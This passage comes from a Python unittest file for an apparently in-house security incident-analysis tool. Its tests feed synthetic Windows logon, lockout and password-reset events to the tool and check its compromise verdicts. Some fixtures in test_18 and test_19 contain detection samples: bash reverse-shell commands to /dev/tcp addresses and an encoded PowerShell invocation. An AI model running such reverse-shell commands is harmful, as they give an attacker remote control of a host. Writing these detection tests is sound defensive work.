            MUST stay compromise everywhere (compromise_logon, after_lock, auth.valid 'after a lockout',
            compromise_count >= 1, compromise lead without unlock)."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import temporal, workspace
        from app.services import workbench as wb

        def _mk_ev(t, host, account, target, code, result, meaning, ip, logon_id, kind="logon"):
            return {
                "t": t, "sourcetype": "XmlWinEventLog:Security", "host": host, "target_host": host,
                "kind": kind, "account": account, "target": target, "code": code, "result": result,
                "meaning": meaning, "ip": ip, "src_ip": ip, "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": logon_id, "raw": "",
            }

        def _run_case(slug, rows):
            tmp = tempfile.mkdtemp()
            self.addCleanup(shutil.rmtree, tmp, True)
            inv = Path(tmp) / slug
            ed = inv / "entities"
            ed.mkdir(parents=True)
            (inv / "investigation.json").write_text(json.dumps({"slug": slug, "name": slug}), encoding="utf-8")
            (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\user_x"}]}', encoding="utf-8")

            dbp = ed / "mapper.db"
            con = sqlite3.connect(dbp)
            con.executescript(mapper_store.SCHEMA)
            auth_store.create(con)
            con.executescript(anom_mod.SCHEMA)
            blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
            with con:
                con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                            ("seeds/01_x/raw/win__sec", min(r[0] for r in rows), max(r[0] for r in rows), len(rows), blob))
                con.execute("INSERT INTO pt VALUES (?, '', ?, ?, ?)",
                            ("seeds/01_x/raw/win__sec", len(rows), min(r[0] for r in rows), max(r[0] for r in rows)))
            con.close()
            res, model, _, _ = incident.prepare(ed)
            workspace.save(ed, res, model, title=slug)
            ev = temporal.read_evidence_ro(dbp)
            snap = workspace.read(ed)
            md = incident.markdown(slug, res, model)
            return res, ev, snap, md

        t0 = 1700170000.0

        # Case A1: 4740 CORP\user_x (app01) -> 4767 bare 'user_x' with domain CORP (dc01) -> 4624 CORP\user_x (app01)
        # Case A2: 4740 CORP\user_x (app01) -> 4767 UPN 'user_x@corp.example' (dc01) -> 4624 CORP\user_x (app01)
        # Case A3: cross-host 4740 CORP\user_x (dc01) -> 4767 bare 'user_x' + domain CORP (dc01) -> 4624 (app01)
        same_principal_variants = [
            ("a1_bare_dom", "app01.example", "user_x", "CORP"),
            ("a2_upn", "app01.example", "user_x@corp.example", ""),
            ("a3_cross_host_bare_dom", "dc01.example", "user_x", "CORP"),
        ]
        for label, lock_host, unlk_acct, unlk_dom in same_principal_variants:
            rows_a = [
                (t0, f"{label}_lk", _mk_ev(t0, lock_host, "CORP\\user_x", "CORP", "4740 0x0", "locked", "account locked out", "198.51.100.61", "")),
                (t0 + 120.0, f"{label}_unlk", _mk_ev(t0 + 120.0, "dc01.example", unlk_acct, unlk_dom, "4767 0x0", "success", "account unlocked", "", "", kind="account")),
                (t0 + 300.0, f"{label}_ok", _mk_ev(t0 + 300.0, "app01.example", "CORP\\user_x", "CORP", "4624 0x0", "success", "logon type 3", "198.51.100.61", "0xd01")),
            ]
            res_a, ev_a, snap_a, md_a = _run_case(label, rows_a)
            self.assertFalse(
                any(o["kind"] == "compromise_logon" for o in ev_a["observations"]),
                f"[{label}] unlocked same principal must NOT emit compromise_logon: {ev_a['observations']}",
            )
            for lr in ((snap_a.get("logons") or {}).get("rows") or ()):
                self.assertFalse(lr.get("after_lock"), f"[{label}] logons row must NOT be after_lock: {lr}")
            for ap in ((snap_a.get("logons") or {}).get("accounts") or ()):
                self.assertFalse(ap.get("after_lock"), f"[{label}] account profile must NOT be after_lock: {ap}")
            auth_valid = [f for f in (res_a.get("findings") or ()) if f.get("rule") == "auth.valid"]
            for fv in auth_valid:
                self.assertNotIn("after a lockout", str(fv.get("detail") or "").lower(),
                                 f"[{label}] auth.valid must NOT claim 'after a lockout': {fv}")
            sm_a = (snap_a.get("assessment") or {}).get("summary") or {}
            self.assertEqual(sm_a.get("at_risk_count", 0), 0, f"[{label}] expected at_risk_count 0: {sm_a}")
            self.assertEqual(sm_a.get("compromise_count", 0), 0, f"[{label}] expected compromise_count 0: {sm_a}")
            beh_a = snap_a.get("behaviour") or {}
            self.assertIn("unlock", str(beh_a.get("lead_line") or "").lower(),
                          f"[{label}] lead line must cite the unlock: {beh_a}")
            self.assertIn("unlock", md_a.lower())

        # Counter-case B: 4767 unlock is for a DIFFERENT domain's user_x (OTHER\user_x & user_x@other.example)
        for label, other_acct, other_dom in (
            ("b_other_nt", "OTHER\\user_x", "OTHER"),
            ("b_other_upn", "user_x@other.example", ""),
        ):
            rows_b = [
                (t0, f"{label}_lk", _mk_ev(t0, "app01.example", "CORP\\user_x", "CORP", "4740 0x0", "locked", "account locked out", "198.51.100.62", "")),
                (t0 + 120.0, f"{label}_unlk", _mk_ev(t0 + 120.0, "dc02.example", other_acct, other_dom, "4767 0x0", "success", "account unlocked", "", "", kind="account")),
                (t0 + 300.0, f"{label}_ok", _mk_ev(t0 + 300.0, "app01.example", "CORP\\user_x", "CORP", "4624 0x0", "success", "logon type 3", "198.51.100.62", "0xd02")),
            ]
            res_b, ev_b, snap_b, _ = _run_case(label, rows_b)
            self.assertTrue(
                any(o["kind"] == "compromise_logon" for o in ev_b["observations"]),
                f"[{label}] different-domain unlock must NOT cancel compromise_logon!",
            )
            self.assertTrue(
                any(lr.get("after_lock") for lr in ((snap_b.get("logons") or {}).get("rows") or ())),
                f"[{label}] different-domain unlock must keep logons row after_lock=True!",
            )
            auth_valid_b = [f for f in (res_b.get("findings") or ()) if f.get("rule") == "auth.valid"]
            self.assertTrue(
                any("after a lockout" in str(f.get("detail") or "").lower() for f in auth_valid_b),
                f"[{label}] different-domain unlock must keep 'after a lockout' in auth.valid: {auth_valid_b}",
            )
            sm_b = (snap_b.get("assessment") or {}).get("summary") or {}
            self.assertGreaterEqual(sm_b.get("compromise_count", 0), 1,
                                    f"[{label}] different-domain unlock must keep compromise_count >= 1: {sm_b}")
            beh_b = snap_b.get("behaviour") or {}
            self.assertEqual(beh_b.get("verdict"), "lead")
            self.assertEqual((beh_b.get("lead") or {}).get("kind"), "compromise")
            self.assertIn("no unlock", str(beh_b.get("lead_line") or "").lower(),
                          f"[{label}] different-domain unlock lead must still state no unlock: {beh_b}")

        # Verify REPORT_VERSION bumped to >= 62 so stored v61 reports regenerate
        self.assertGreaterEqual(incident.REPORT_VERSION, 62)
        tmp_v61 = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp_v61, True)
        inv_v61 = Path(tmp_v61) / "v61"
        ed_v61 = inv_v61 / "entities"
        ed_v61.mkdir(parents=True)
        published.path(ed_v61, "incident_report.html").write_text(
            '<!doctype html><meta name="voyager-report" content="61"><title>Old</title>' + (" " * 600) + "</html>",
            encoding="utf-8",
        )
        self.assertFalse(wb._report_is_valid_current(inv_v61, incident.REPORT_VERSION))

    def test_17_1892_logon_detection_provenance_only_never_title_wording(self):
        """18.92 (REPORT_VERSION 63): temporal.extract_production_evidence decides whether a high
        detection relation came from the logons analyser by PROVENANCE ONLY (rule in logon analyser
        rules or synthetic 'logons · <st>' source), NEVER by title words.
          - auth_block present + high detection from non-logon source whose title contains 'logon':
            MUST stay an execution effect and appear in compromise evidence.
          - Stored v62 report rejected at REPORT_VERSION >= 63."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.anomalies import detect as anom_detect
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import temporal, workspace
        from app.services import workbench as wb

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "prov_only"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"prov","name":"Prov Only"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"198.51.100.77"}]}', encoding="utf-8")

        t0 = 1700180000.0
        auth_rows = [
            (t0 - 60.0, "p17_auth", {
                "t": t0 - 60.0, "sourcetype": "XmlWinEventLog:Security", "host": "srv01.example",
                "target_host": "srv01.example", "kind": "logon", "account": "CORP\\user_z",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.77", "src_ip": "198.51.100.77", "src_host": "", "os_user": "",
                "via": "NTLM", "logon_id": "0xe01", "raw": "",
            }),
        ]
        blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in auth_rows).encode("utf-8"))
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_p/raw/win__sec", t0 - 60.0, t0 - 60.0, 1, blob))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_p/raw/win__sec", t0 - 60.0, t0))
        con.close()

        # Non-logon host-source high detection whose title contains the word 'logon'
        res0 = anom_detect.analyse(ed)
        res0["findings"] = list(res0.get("findings") or []) + [{
            "id": "h1", "cat": "alert", "sev": "high", "rule": "host.logon_script",
            "title": "Suspicious logon script execution",
            "criterion": "high-severity host alert on a logon script",
            "idx": "hostsec", "st": "sysmon", "source": "hostsec · sysmon",
            "value": "198.51.100.77", "t0": t0, "t1": t0, "count": 1,
            "detail": "logon script executed on srv01.example",
            "hits": [], "accounts": [], "addresses": ["198.51.100.77"],
            "hosts": ["srv01.example"], "related": [], "detections": [],
            "raw_events": [(t0, "srv01.example", "script=netlogon.bat src=198.51.100.77")],
        }]

        res, model, _, _ = incident.prepare(ed, res0)
        workspace.save(ed, res, model, title="Provenance Only Case")
        ev = temporal.read_evidence_ro(dbp)
        snap = workspace.read(ed)

        exec_obs = [o for o in ev["observations"] if o["kind"] == "execution" and o["outcome"] == temporal.OUTCOME_EFFECT]
        self.assertTrue(
            exec_obs,
            f"non-logon high detection with 'logon' in title MUST stay an execution effect when auth_block exists: {ev['observations']}",
        )
        beh = snap.get("behaviour") or {}
        self.assertEqual(beh.get("verdict"), "lead", f"expected compromise lead, got {beh}")
        self.assertEqual((beh.get("lead") or {}).get("kind"), "compromise", f"expected compromise lead: {beh}")
        self.assertGreaterEqual((beh.get("lead") or {}).get("observed_effects", 0), 1)

        # REPORT_VERSION >= 63 rejects stored v62 report
        self.assertGreaterEqual(incident.REPORT_VERSION, 63)
        published.path(ed, "incident_report.html").write_text(
            '<!doctype html><meta name="voyager-report" content="62"><title>Old</title>' + (" " * 600) + "</html>",
            encoding="utf-8",
        )
        self.assertFalse(wb._report_is_valid_current(inv, incident.REPORT_VERSION))

    def test_18_1893a_isolated_effects_stay_separate_chains_not_confirmed_and_unrelated_shown(self):
        """18.93 (1a): Two isolated effects on different hosts from different sourcetypes with NO shared
        entity MUST form two separate chains (1 independent source each, never Confirmed/strong), with
        the second surfaced as an explicit 'unrelated' explanation and unlinked item naming host & episode."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "iso"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"iso","name":"Isolated"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"srv01.example"},{"value":"srv02.example"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)
        t0 = 1700200000.0
        with con:
            con.execute("INSERT INTO anom_run VALUES (?, 'os1', 'audit')", ("seeds/01_a/raw/os1__audit",))
            con.execute("INSERT INTO anom_run VALUES (?, 'os2', 'sysmon')", ("seeds/02_b/raw/os2__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"iso_1", "seeds/01_a/raw/os1__audit", t0, "os1", "audit", "srv01.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.81/4441 0>&1"'),
            )
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"iso_2", "seeds/02_b/raw/os2__sysmon", t0 + 120.0, "os2", "sysmon", "srv02.example", "unix.revshell",
                 f'type=EXECVE msg=audit({t0 + 120.0}:1): argc=3 a0="bash" a1="-i" a2=">& /dev/tcp/198.51.100.82/4442 0>&1"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_a/raw/os1__audit", t0, t0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/02_b/raw/os2__sysmon", t0 + 120.0, t0 + 120.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Isolated Actors")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        self.assertEqual(lead.get("independent_sources"), 1,
                         f"two isolated actors must NOT pool sources into 2: {lead}")
        self.assertNotEqual(lead.get("confidence"), "strong",
                            f"isolated single-source chain must NOT be strong: {lead}")
        self.assertFalse(str(lead.get("title") or "").lower().startswith("confirmed"),
                         f"isolated single-source chain must NOT be Confirmed: {lead}")
        unrelated = beh.get("unrelated") or []
        self.assertEqual(len(unrelated), 1, f"second isolated chain must be surfaced as unrelated: {beh}")
        self.assertTrue(unrelated[0].get("episodes"), f"unrelated chain must cite its episodes: {unrelated[0]}")
        self.assertIn("srv02.example", json.dumps(unrelated[0]).lower())
        ro = behaviour.read_behaviour_ro(dbp)
        unrel_exps = [e for e in ro["explanations"] if e["kind"] == "unrelated"]
        self.assertEqual(len(unrel_exps), 1, f"ev_explanation must include an 'unrelated' row: {ro['explanations']}")
        self.assertEqual(unrel_exps[0]["independent_sources"], 1)

    def test_19_1893b_linked_control_shared_account_in_time_order_is_one_confirmed_chain(self):
        """18.93 (1b): Linked control — the same two effects on different hosts/sourcetypes joined by a
        shared account in time order MUST form ONE chain with 2 independent sources and allow Confirmed/strong."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "lnk"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"lnk","name":"Linked"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\actor_b"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)
        t0 = 1700205000.0
        with con:
            con.execute("INSERT INTO anom_run VALUES (?, 'os1', 'audit')", ("seeds/01_a/raw/os1__audit",))
            con.execute("INSERT INTO anom_run VALUES (?, 'os2', 'sysmon')", ("seeds/01_a/raw/os2__sysmon",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"lnk_1", "seeds/01_a/raw/os1__audit", t0, "os1", "audit", "srv01.example", "win.encoded_ps",
                 'EventCode=1 User=CORP\\actor_b Computer=srv01.example Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"lnk_2", "seeds/01_a/raw/os2__sysmon", t0 + 120.0, "os2", "sysmon", "srv02.example", "win.encoded_ps",
                 'EventCode=1 User=CORP\\actor_b Computer=srv02.example Image=powershell.exe CommandLine="powershell -enc SQBFAFgA"'),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_a/raw/os1__audit", t0, t0))
            con.execute("INSERT INTO pt VALUES (?, '', 1, ?, ?)", ("seeds/01_a/raw/os2__sysmon", t0 + 120.0, t0 + 120.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Linked Actor")
        snap = workspace.read(ed)
        beh = snap.get("behaviour") or {}
        lead = beh.get("lead") or {}
        self.assertEqual(lead.get("independent_sources"), 2, f"linked chain must have 2 sources: {lead}")
        self.assertEqual(lead.get("confidence"), "strong", f"linked 2-source chain must be strong: {lead}")
        self.assertTrue(str(lead.get("title") or "").lower().startswith("confirmed"))
        self.assertEqual(beh.get("unrelated") or [], [], f"linked control must have no unrelated chains: {beh}")

    def test_20_1893c_duplicate_origin_or_derived_detection_counts_as_one_effect_and_one_source(self):
        """18.93 (1c): One origin seen twice (forwarded duplicate feed across two index/st pairs, OR an
        observation plus a derived detection sharing proof_ref) MUST count as 1 effect and 1 source."""
        from voyager.analyzers.incident import behaviour, temporal

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        ed = Path(tmp) / "entities"
        ed.mkdir(parents=True)
        sqlite3.connect(ed / "mapper.db").close()
        t0 = 1700210000.0

        # (i) Forwarded duplicate of one execution event across two index/sourcetype pairs
        ev_fwd = {
            "anchor_id": "O1",
            "observations": [
                {"obs_id": "O1", "kind": "execution", "subject_typ": "host", "subject_val": "srv01.example",
                 "target_typ": "host", "target_val": "srv01.example", "host": "srv01.example",
                 "source": "idx_a · os:audit", "time_kind": "point", "t0": t0, "t1": t0,
                 "event_sig": "sig_exec_dup", "proof_refs": ["hit:a"], "outcome": temporal.OUTCOME_EFFECT, "summary": "shell"},
                {"obs_id": "O2", "kind": "execution", "subject_typ": "host", "subject_val": "srv01.example",
                 "target_typ": "host", "target_val": "srv01.example", "host": "srv01.example",
                 "source": "idx_b · syslog:fwd", "time_kind": "point", "t0": t0 + 0.3, "t1": t0 + 0.3,
                 "event_sig": "sig_exec_dup", "proof_refs": ["hit:b"], "outcome": temporal.OUTCOME_EFFECT, "summary": "shell"},
            ],
            "aliases": [], "links": [],
            "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
        }
        out_fwd = behaviour.build_behaviour_and_hypotheses(ed, {}, {"steps": [], "context": [], "creds": []}, ev_fwd, {})
        self.assertEqual(out_fwd["lead"]["observed_effects"], 1,
                         f"forwarded duplicate origin must count as 1 effect, not 2: {out_fwd['lead']}")
        self.assertEqual(out_fwd["lead"]["independent_sources"], 1,
                         f"forwarded duplicate origin must count as 1 source, not 2: {out_fwd['lead']}")

        # (ii) Observation + derived detection sharing proof_ref on the same source
        ev_der = {
            "anchor_id": "D1",
            "observations": [
                {"obs_id": "D1", "kind": "execution", "subject_typ": "host", "subject_val": "srv01.example",
                 "target_typ": "host", "target_val": "srv01.example", "host": "srv01.example",
                 "source": "sysmon · xml", "time_kind": "point", "t0": t0, "t1": t0,
                 "event_sig": "ps_1", "proof_refs": ["anom_hit:55"], "outcome": temporal.OUTCOME_EFFECT, "summary": "d1"},
                {"obs_id": "D2", "kind": "cred_access", "subject_typ": "host", "subject_val": "srv01.example",
                 "target_typ": "host", "target_val": "srv01.example", "host": "srv01.example",
                 "source": "sysmon · xml", "time_kind": "point", "t0": t0, "t1": t0,
                 "event_sig": "ps_2", "proof_refs": ["anom_hit:55"], "outcome": temporal.OUTCOME_EFFECT, "summary": "d2"},
            ],
            "aliases": [], "links": [],
            "inference": {"hypotheses": {}, "paths": [], "post_reset_uses": [], "search_incomplete": False},
        }
        out_der = behaviour.build_behaviour_and_hypotheses(ed, {}, {"steps": [], "context": [], "creds": []}, ev_der, {})
        self.assertEqual(out_der["lead"]["observed_effects"], 1,
                         f"derived detection of same raw event must count as 1 effect, not 2: {out_der['lead']}")
        self.assertEqual(out_der["lead"]["independent_sources"], 1)

    def test_21_1893d_reset_then_usual_host_logon_keeps_badge_no_compromise_effect_benign_or_unknown(self):
        """18.93 (2d): Ordinary password reset followed by logon on the account's usual host/IP:
        Stage C badge 'used after reset' stays, Stage D has 0 compromise effects, benign is NOT
        contradicted, and verdict is benign or unknown (with separating fact when unknown)."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "rst_usual"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"rst_usual","name":"Reset Usual"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\user_rst"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700220000.0
        rows = [
            (t0 - 3600.0, "ru_pre", {
                "t": t0 - 3600.0, "sourcetype": "XmlWinEventLog:Security", "host": "wkstn01.example",
                "target_host": "wkstn01.example", "kind": "logon", "account": "CORP\\user_rst",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.91", "src_ip": "198.51.100.91", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "0x101", "raw": "",
            }),
            (t0 + 60.0, "ru_rst", {
                "t": t0 + 60.0, "sourcetype": "XmlWinEventLog:Security", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "account", "account": "CORP\\user_rst",
                "target": "CORP", "code": "4724 0x0", "result": "success", "meaning": "password reset",
                "ip": "", "src_ip": "", "src_host": "", "os_user": "", "via": "", "logon_id": "", "raw": "",
            }),
            (t0 + 300.0, "ru_post", {
                "t": t0 + 300.0, "sourcetype": "XmlWinEventLog:Security", "host": "wkstn01.example",
                "target_host": "wkstn01.example", "kind": "logon", "account": "CORP\\user_rst",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.91", "src_ip": "198.51.100.91", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "0x102", "raw": "",
            }),
        ]
        blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
        with con:
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        ("seeds/01_r/raw/win__sec", t0 - 3600.0, t0 + 300.0, len(rows), blob))
            con.execute("INSERT INTO anom_run VALUES (?, 'app', 'log')", ("seeds/01_r/raw/app__log",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"ru_cred", "seeds/01_r/raw/app__log", t0, "app", "log", "wkstn01.example", "leak.secret",
                 "user=CORP\\user_rst password=RstUsualPass99! host=wkstn01.example"),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 4, ?, ?)", ("seeds/01_r/raw/win__sec", t0 - 3600.0, t0 + 300.0))
        con.close()

        res, model, _, _ = incident.prepare(ed)
        workspace.save(ed, res, model, title="Reset Usual Host")
        snap = workspace.read(ed)
        # Stage C badge MUST still be present!
        self.assertTrue(
            ((snap.get("assessment") or {}).get("chains") or {}).get("post_reset_alerts"),
            "Stage C post-reset alert/badge MUST stay intact!",
        )
        beh = snap.get("behaviour") or {}
        self.assertIn(beh.get("verdict"), ("unknown", "benign"),
                      f"ordinary reset + logon from usual host must NOT lead as compromise: {beh}")
        if beh.get("verdict") == "unknown":
            self.assertIn("separate them", str(beh.get("lead_line") or "").lower(),
                          f"unknown verdict must state the separating fact: {beh}")

    def _reset_maint_case(self, te_cov: dict | None = None):
        """test_22's reset then periodic admin logon through incident.prepare -> workspace.save (`te_cov` as in
        `_lock_case`)."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "rst_maint"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"rst_maint","name":"Reset Maint"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\svc_maint"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700230000.0
        b0 = int(t0 // 60) * 60
        run_id = "seeds/01_m/raw/win__sec"
        rows = [
            (t0 - 3600.0, "rm_pre", {
                "t": t0 - 3600.0, "sourcetype": "XmlWinEventLog:Security", "host": "adm01.example",
                "target_host": "adm01.example", "kind": "logon", "account": "CORP\\svc_maint",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.92", "src_ip": "198.51.100.92", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "0x201", "raw": "",
            }),
            (t0 + 60.0, "rm_rst", {
                "t": t0 + 60.0, "sourcetype": "XmlWinEventLog:Security", "host": "dc01.example",
                "target_host": "dc01.example", "kind": "account", "account": "CORP\\svc_maint",
                "target": "CORP", "code": "4724 0x0", "result": "success", "meaning": "password reset",
                "ip": "", "src_ip": "", "src_host": "", "os_user": "", "via": "", "logon_id": "", "raw": "",
            }),
            (t0 + 3600.0, "rm_post", {
                "t": t0 + 3600.0, "sourcetype": "XmlWinEventLog:Security", "host": "adm01.example",
                "target_host": "adm01.example", "kind": "logon", "account": "CORP\\svc_maint",
                "target": "CORP", "code": "4624 0x0", "result": "success", "meaning": "logon type 3",
                "ip": "198.51.100.92", "src_ip": "198.51.100.92", "src_host": "", "os_user": "",
                "via": "Kerberos", "logon_id": "0x202", "raw": "",
            }),
        ]
        blob = zlib.compress("\n".join(json.dumps([t, k, e]) for t, k, e in rows).encode("utf-8"))
        with con:
            # Established hourly periodic prior cadence for CORP\svc_maint on adm01.example
            for h_off in (6, 5, 4, 3, 2, 1):
                bp = b0 - h_off * 3600
                con.execute("INSERT INTO ent_bin VALUES (?, '', 'account', 'corp\\svc_maint', ?, 2)", (run_id, bp))
                con.execute("INSERT INTO co_bin VALUES ('adm01.example', 'corp\\svc_maint', ?, '', ?, 2)", (run_id, bp))
            con.execute("INSERT INTO auth_block (run, tmin, tmax, n, data) VALUES (?, ?, ?, ?, ?)",
                        (run_id, t0 - 3600.0, t0 + 3600.0, len(rows), blob))
            con.execute("INSERT INTO anom_run VALUES (?, 'app', 'log')", ("seeds/01_m/raw/app__log",))
            con.execute(
                "INSERT INTO anom_hit (h, run, t, idx, st, host, rules, raw) VALUES (?, ?, ?, ?, ?, ?, ?, ?)",
                (b"rm_cred", "seeds/01_m/raw/app__log", t0, "app", "log", "adm01.example", "leak.secret",
                 "user=CORP\\svc_maint password=MaintPass99! host=adm01.example"),
            )
            con.execute("INSERT INTO pt VALUES (?, '', 4, ?, ?)", (run_id, t0 - 3600.0, t0 + 3600.0))
        con.close()

        with self._temporal_cov(te_cov):
            res, model, _, _ = incident.prepare(ed)
            workspace.save(ed, res, model, title="Reset Periodic Admin")
        snap = workspace.read(ed)
        return snap, dbp

    def test_22_1893e_reset_then_periodic_admin_logon_makes_maintenance_credible_not_compromise(self):
        """18.93 (2e): Password reset followed by a periodic administrative logon matching an established
        prior cadence MUST make the maintenance/benign explanation credible and NOT lead as compromise."""
        from voyager.analyzers.incident import behaviour

        snap, dbp = self._reset_maint_case()
        beh = snap.get("behaviour") or {}
        self.assertIn(beh.get("verdict"), ("benign", "unknown"),
                      f"periodic maintenance after reset must NOT lead as compromise: {beh}")
        ro = behaviour.read_behaviour_ro(dbp)
        ben_exps = [e for e in ro["explanations"] if e["kind"] == "benign"]
        self.assertTrue(ben_exps and ben_exps[0]["verdict"] != "eliminated",
                        f"maintenance/benign explanation must remain credible (not eliminated): {ben_exps}")
        all_txt = (json.dumps(beh) + json.dumps(ben_exps)).lower()
        self.assertTrue(
            "schedule" in all_txt or "maintenance" in all_txt or "cadence" in all_txt or "periodic" in all_txt,
            f"scheduled administration / periodic cadence must be cited in benign explanation: {all_txt}",
        )

    def test_23_1893f_reset_then_new_host_use_plus_other_source_execution_supports_compromise(self):
        """18.93 (2f): Password reset followed by logon on a NEW host plus an execution effect on that
        host from another sourcetype MUST support compromise and contradict benign."""
        from voyager import mapper_store
        from voyager.analyzers import anomalies as anom_mod, incident
        from voyager.analyzers.auth import store as auth_store
        from voyager.analyzers.incident import behaviour, workspace

        tmp = tempfile.mkdtemp()
        self.addCleanup(shutil.rmtree, tmp, True)
        inv = Path(tmp) / "rst_comp"
        ed = inv / "entities"
        ed.mkdir(parents=True)
        (inv / "investigation.json").write_text('{"slug":"rst_comp","name":"Reset Comp"}', encoding="utf-8")
        (ed / "case.json").write_text('{"seeds":[{"value":"CORP\\\\user_comp"}]}', encoding="utf-8")
        dbp = ed / "mapper.db"
        con = sqlite3.connect(dbp)
        con.executescript(mapper_store.SCHEMA)
        auth_store.create(con)
        con.executescript(anom_mod.SCHEMA)

        t0 = 1700240000.0
        rows = [
            (t0 - 3600.0, "rc_pre", {
                "t": t0 - 3600.0, "sourcetype": "XmlWinEventLog:Security", "host": "wkstn01.example",
